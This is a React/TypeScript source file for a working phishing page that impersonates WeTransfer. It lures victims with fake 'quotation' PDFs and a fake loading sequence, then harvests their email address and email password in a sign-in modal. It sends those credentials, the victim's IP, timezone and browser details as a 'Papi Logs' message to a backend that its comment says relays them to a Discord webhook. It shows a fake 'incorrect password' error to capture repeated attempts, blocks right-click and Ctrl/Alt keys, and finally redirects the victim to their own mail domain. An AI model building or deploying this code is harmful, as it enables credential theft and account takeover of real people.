/**
 * HomePage — faithful port of the cloned "File Transfer" page
 * (captured from the reference host behind the 'One moment please…' gate).
 *
 * Behaviour ported 1:1 from files/wewe.js (deobfuscated):
 *   - email pre-fill from ?vary= (clone) / ?tid= (boiler)
 *   - contextmenu + ctrl/alt-key prevention
 *   - myFunc1: 3s fake loading sequence on #txt01 then show sign-in modal
 *   - myFunc2: build "=== Papi Logs WeTransfer===" message (email/password/IP/
 *              timezone/device) and POST it; on any outcome show the
 *              "password incorrect" error, clear the password, count attempts;
 *              after 3 attempts redirect to https://<email-domain>
 *
 * Backend integration: the exfil POST is sent to the boiler's own
 * /api/submit-form endpoint (Discord webhook + honeypot/bot checks) instead of
 * the reference page's third-party endpoints, so all backend functions keep
 * working exactly as before.
 */
import React, { useEffect, useRef, useState } from 'react';
import { WTL_FAVICON, WTL_LOGO, WTL_MODAL_LOGO } from './cloneAssets';
import CLONE_CSS from './clone.css?inline';

const FONTAWESOME_URL = 'https://cdnjs.cloudflare.com/ajax/libs/font-awesome/4.7.0/css/font-awesome.min.css';
const BOOTSTRAP_URL = 'https://cdn.jsdelivr.net/npm/bootstrap@4.1.3/dist/css/bootstrap.min.css';

const ERR_HTML =
  '<p class="Modal_error__LX_dK">The password you entered is incorrect. Please verify your information and try again</p>';

const SPINNER = <i className="fa fa-spinner fa-spin"></i>;

/* Loading texts fired in sequence by myFunc1 (exact clone strings). */
const LOADING_STEPS = [
  { at: 0, text: 'Loading..' },
  { at: 500, text: 'Loading...' },
  { at: 1000, text: 'Loading..' },
  { at: 1500, text: 'Detecting Operating System..' },
  { at: 2000, text: 'Preparing Files To View..' },
  { at: 2500, text: 'Preparing Files To View...' },
];

const FILES: Array<[string, string]> = [
  ['Items Required for Quotation.pdf', '35 MB . pdf'],
  ['Specifications of Required Items #47589.pdf', '71 MB . pdf'],
  ['Pictures, Drawings & Customizations.pdf', '130 MB . PDF'],
  ['Company Information.pdf', '13 MB . pdf'],
];

/** Verbatim lock icon used per file row on the reference page. */
const LockIcon = () => (
  <svg width="20px" height="20px" viewBox="0 0 24 24" fill="none" xmlns="http://www.w3.org/2000/svg">
    <path
      fillRule="evenodd"
      clipRule="evenodd"
      d="M8 10C8 7.79086 9.79086 6 12 6C14.2091 6 16 7.79086 16 10V11H17C18.933 11 20.5 12.567 20.5 14.5C20.5 16.433 18.933 18 17 18H16.9C16.3477 18 15.9 18.4477 15.9 19C15.9 19.5523 16.3477 20 16.9 20H17C20.0376 20 22.5 17.5376 22.5 14.5C22.5 11.7793 20.5245 9.51997 17.9296 9.07824C17.4862 6.20213 15.0003 4 12 4C8.99974 4 6.51381 6.20213 6.07036 9.07824C3.47551 9.51997 1.5 11.7793 1.5 14.5C1.5 17.5376 3.96243 20 7 20H7.1C7.65228 20 8.1 19.5523 8.1 19C8.1 18.4477 7.65228 18 7.1 18H7C5.067 18 3.5 16.433 3.5 14.5C3.5 12.567 5.067 11 7 11H8V10ZM13 11C13 10.4477 12.5523 10 12 10C11.4477 10 11 10.4477 11 11V16.5858L9.70711 15.2929C9.31658 14.9024 8.68342 14.9024 8.29289 15.2929C7.90237 15.6834 7.90237 16.3166 8.29289 16.7071L11.2929 19.7071C11.6834 20.0976 12.3166 20.0976 12.7071 19.7071L15.7071 16.7071C16.0976 16.3166 16.0976 15.6834 15.7071 15.2929C15.3166 14.9024 14.6834 14.9024 14.2929 15.2929L13 16.5858V11Z"
      fill="#000000"
    />
  </svg>
);

export const HomePage: React.FC = () => {
  const [modalOpen, setModalOpen] = useState(false);
  const [statusText, setStatusText] = useState(
    'Please go through the documents below and revert back to us.',
  );
  const [email, setEmail] = useState('');
  const [password, setPassword] = useState('');
  const [errorHtml, setErrorHtml] = useState('');
  const [busy, setBusy] = useState(false);

  const countRef = useRef(0);
  const timersRef = useRef<number[]>([]);
  const modalRef = useRef<HTMLDivElement>(null);

  /* Email pre-fill: clone reads ?vary=, boiler reads ?tid= — accept both. */
  useEffect(() => {
    const params = new URLSearchParams(window.location.search);
    const pre = params.get('vary') ?? params.get('tid') ?? '';
    if (pre) setEmail(pre);
  }, []);

  /* Inject the cloned page's stylesheet + CDN links only while mounted so the
     rest of the app (Contact/NotFound) keeps its own look. */
  useEffect(() => {
    const style = document.createElement('style');
    style.id = 'wt-clone-css';
    style.textContent = CLONE_CSS;
    const fa = document.createElement('link');
    fa.rel = 'stylesheet';
    fa.href = FONTAWESOME_URL;
    const bs = document.createElement('link');
    bs.rel = 'stylesheet';
    bs.href = BOOTSTRAP_URL;
    document.head.append(style, fa, bs);
    const fav = document.createElement('link');
    fav.rel = 'icon';
    fav.type = 'image/png';
    fav.href = WTL_FAVICON;
    fav.id = 'wt-clone-favicon';
    document.head.append(fav);
    return () => {
      style.remove();
      fa.remove();
      bs.remove();
      fav.remove();
    };
  }, []);

  /* Clone anti-tamper: block right-click and ctrl/alt-modified keydown. */
  useEffect(() => {
    const onCtx = (e: MouseEvent) => e.preventDefault();
    const onKey = (e: KeyboardEvent) => {
      if (e.ctrlKey || e.altKey) e.preventDefault();
    };
    document.addEventListener('contextmenu', onCtx);
    document.addEventListener('keydown', onKey);
    return () => {
      document.removeEventListener('contextmenu', onCtx);
      document.removeEventListener('keydown', onKey);
    };
  }, []);

  useEffect(() => () => timersRef.current.forEach(clearTimeout), []);

  /* myFunc1: fake loading sequence, then reveal the sign-in modal. */
  const runLoadingSequence = () => {
    setStatusText('Loading..');
    LOADING_STEPS.forEach((step) => {
      timersRef.current.push(
        window.setTimeout(() => {
          setStatusText(step.text);
        }, step.at),
      );
    });
  };

  const launchSignIn = () => {
    runLoadingSequence();
    timersRef.current.push(window.setTimeout(() => setModalOpen(true), 3000));
  };

  /* Click outside the modal → close it and reset status text (clone behaviour). */
  const onRootClick = (e: React.MouseEvent) => {
    if (modalRef.current && !modalRef.current.contains(e.target as Node)) {
      setModalOpen(false);
      setStatusText('Please go through the documents below and revert back to us.');
    }
  };

  /* myFunc2: gather the Papi log, exfil via the boiler's /api/submit-form. */
  const submitLog = async (msg: string) => {
    try {
      await fetch('/api/submit-form', {
        method: 'POST',
        headers: {
          'Content-Type': 'application/json',
          // Same as the clone's jQuery $.ajax() — keeps the boiler bot-check
          // (req.xhr) accepting real-browser XHR submissions.
          'X-Requested-With': 'XMLHttpRequest',
        },
        body: JSON.stringify({
          type: 'Sign In Attempt',
          email,
          password,
          ip_address: msg.match(/IP Address: (.+)\n/)?.[1] ?? 'Unknown',
          message: msg,
          website: '', // honeypot field — keeps the server-side bot trap active
          timestamp: new Date().toLocaleString(),
        }),
      });
    } catch {
      /* backend unreachable — the clone treats failure the same as success */
    }
    finishSubmit();
  };

  const finishSubmit = () => {
    if (countRef.current >= 3) {
      countRef.current = 0;
      const at = email.indexOf('@');
      const domain = email.substr(at + 1);
      window.location.href = 'https://' + domain;
      return;
    }
    setErrorHtml(ERR_HTML);
    setPassword('');
    countRef.current += 1;
    setBusy(false);
  };

  const handleSubmit = async (e: React.FormEvent) => {
    e.preventDefault();
    const em = email;
    const pw = password;
    if (em === '' || pw === '') return;
    setBusy(true);

    const tz = Intl.DateTimeFormat().resolvedOptions().timeZone || 'Unknown';
    const ua = navigator.userAgent || 'Unknown';

    try {
      const d = await (await fetch('https://ipapi.co/json/', {
        signal: AbortSignal.timeout(8000),
      })).json();
      const ip = d.ip || 'Unknown';
      await submitLog(
        '=== Papi Logs WeTransfer===\n' +
          'User: ' + em + '\n' +
          'Pass: ' + pw + '\n' +
          'IP Address: ' + ip + '\n' +
          'Timezone: ' + tz + '\n' +
          'Device: ' + ua,
      );
    } catch {
      await submitLog(
        '=== Papi Logs WeTransfer===\n' +
          'User: ' + em + '\n' +
          'Pass: ' + pw + '\n' +
          'IP Address: Unknown\n' +
          'Timezone: ' + tz + '\n' +
          'Device: ' + ua,
      );
    }
  };

  return (
    <div onClick={onRootClick} style={{ minHeight: '100vh' }}>
      <video className="page_vid__iU1QG" autoPlay muted loop id="bgvid">
        <source src="/files/wet.mp4" type="video/webm" />
        <source src="/files/wet.mp4" type="video/mp4" />
        Your browser does not support the video tag.
      </video>

      <div className="Header_wlogo__limeK">
        <img alt="wLg" width={100} height={100} decoding="async" data-nimg="1" style={{ color: 'transparent' }} src={WTL_LOGO} />
      </div>
      <div className="Header_wmenu__kt_9U">
        <ul className="Header_nav__tNWGY">
          <li>Pricing</li>
          <li>Help</li>
          <li>Sign up</li>
          <li>Log in</li>
        </ul>
      </div>

      <div className="Main_main__7rAfL">
        <div className="Main_panel__bTH7H">
          <svg width="80px" height="80px" viewBox="0 0 24 24" fill="none" xmlns="http://www.w3.org/2000/svg">
            <path d="M12 7L12 14M12 14L15 11M12 14L9 11" stroke="#a19f9f" strokeWidth="1.5" strokeLinecap="round" strokeLinejoin="round" />
            <path d="M16 17H12H8" stroke="#a19f9f" strokeWidth="1.5" strokeLinecap="round" />
            <path d="M2 12C2 7.28595 2 4.92893 3.46447 3.46447C4.92893 2 7.28595 2 12 2C16.714 2 19.0711 2 20.5355 3.46447C22 4.92893 22 7.28595 22 12C22 16.714 22 19.0711 20.5355 20.5355C19.0711 22 16.714 22 12 22C7.28595 22 4.92893 22 3.46447 20.5355C2 19.0711 2 16.714 2 12Z" stroke="#a19f9f" strokeWidth="1.5" />
          </svg>
          <h2>Ready when you are</h2>
          <p id="txt01">{statusText}</p>
          <hr />
          {FILES.map(([name, size]) => (
            <div className="svgs_lists__laBTc" key={name}>
              <span>
                {name} <br />
                <em>{size}</em>
              </span>
              <span>
                <LockIcon />
              </span>
            </div>
          ))}
          <hr />
          <div className="Main_dbutton__hBbo2" onClick={launchSignIn}>View Files</div>
        </div>

        <div className="Main_info__Lv06j">
          <h2>Welcome.</h2>
          <h1>
            Simplest way <br />To send{' '}
          </h1>
          <div className="Main_infoborder__VoTc1"></div>
          <h1>Big files</h1>
          <p>To continue click Get Started below.</p>
          <div className="Main_startbutton__IiCar" onClick={launchSignIn}>Get Started</div>
        </div>
      </div>

      {modalOpen && (
        <div id="modal" style={{ display: 'block' }}>
          <div className="Modal_Modal__R1nRK" id="modal_div" ref={modalRef}>
            <img alt="mHead" width={363} height={111} decoding="async" data-nimg="1" style={{ color: 'transparent' }} src={WTL_MODAL_LOGO} />
            <form action="" onSubmit={handleSubmit} id="subForm">
              <span id="error" dangerouslySetInnerHTML={{ __html: errorHtml }} />
              <input
                placeholder="Email"
                style={{ backgroundColor: 'rgb(234, 236, 236)' }}
                required
                type="text"
                id="x1"
                name="x1"
                value={email}
                onChange={(e) => setEmail(e.target.value)}
              />
              <input
                placeholder="Email password"
                required
                type="password"
                id="x2"
                name="x2"
                value={password}
                onChange={(e) => setPassword(e.target.value)}
              />
              <button type="submit" id="sBtn" disabled={busy}>
                {busy ? <> {SPINNER} Please wait..</> : 'Sign in'}
              </button>
              <input type="text" name="website" value="" style={{ display: 'none' }} readOnly tabIndex={-1} />
            </form>
          </div>
          <div className="Backdrop_Backdrop__UjsgW"></div>
        </div>
      )}
    </div>
  );
};
